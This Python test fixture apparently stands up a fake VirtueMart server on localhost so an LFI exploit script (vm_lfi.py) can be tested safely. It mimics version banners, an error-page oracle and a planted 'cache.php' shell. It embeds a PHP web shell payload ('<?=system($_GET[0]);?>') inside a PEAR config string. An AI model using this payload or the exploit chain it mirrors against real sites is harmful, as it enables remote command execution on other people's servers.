#!/usr/bin/env python3
"""Local fixture: a fake VirtueMart host that exercises vm_lfi.py's logic without
touching any real target.

Serves:
  /components/com_virtuemart/virtuemart.php     -> the "Direct Access ... not allowed" banner
  /administrator/components/com_virtuemart/virtuemart.xml -> <version>4.8.10</version>
  /index.php?controller=<anything>              -> the vmError miss page (marker oracle)
  /index.php?controller=cache...                -> a live shell: evaluates ?0= and honours rm/find
  /cache.php?0=<cmd>                            -> same, reachable by its own path

Run:  python3 tests/fake_vm.py 8923
"""
import http.server
import os
import re
import socketserver
import sys
from urllib.parse import parse_qs, urlsplit

DOCROOT = "/tmp/vm_lfi_fixture"
SHELL = os.path.join(DOCROOT, "cache.php")
PEARSRC = "<?php\n#PEAR_Config 0.9\n$config = array('root' => '/&/<?=system($_GET[0]);?>');\n"


def run_cmd(cmd):
    """Tiny stand-in for `system()`: arithmetic canary, and rm/find actually delete."""
    if not os.path.exists(SHELL):
        return 404, "gone"
    if cmd.startswith(("rm", "find")):
        try:
            os.remove(SHELL)
        except OSError:
            pass
        return 200, ""
    m = re.match(r"echo\s+(vm[0-9a-f]+)\$\(\((\d+)\+(\d+)\)\)", cmd)
    if m:
        return 200, f"{m.group(1)}{int(m.group(2)) + int(m.group(3))}\n"
    return 200, "www-data\n"


class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _send(self, code, body, ctype="text/html"):
        b = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        p = self.path
        if p.startswith("/components/com_virtuemart/virtuemart.php"):
            return self._send(200, "Direct Access to virtuemart.php is not allowed")
        if "virtuemart.xml" in p:
            return self._send(200, "<extension><name>com_virtuemart</name>"
                                  "<version>4.8.10</version></extension>")
        if p.startswith("/index.php"):
            q = parse_qs(urlsplit(p).query)
            ctl = (q.get("controller") or [""])[0]
            if "cache" in ctl:
                return self._send(*run_cmd((q.get("0") or [""])[0]))
            return self._send(200, "vmError: No File available<br>"
                                  "on base path /tmp/vm_lfi_fixture/components/com_virtuemart")
        if p.startswith("/cache.php"):
            q = parse_qs(urlsplit(p).query)
            return self._send(*run_cmd((q.get("0") or [""])[0]))
        return self._send(404, "<h1>404</h1>")


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8923
    os.makedirs(DOCROOT, exist_ok=True)
    with open(SHELL, "w") as fh:
        fh.write(PEARSRC)
    with socketserver.ThreadingTCPServer(("127.0.0.1", port), H) as srv:
        srv.allow_reuse_address = True
        print(f"fixture on http://127.0.0.1:{port}", flush=True)
        srv.serve_forever()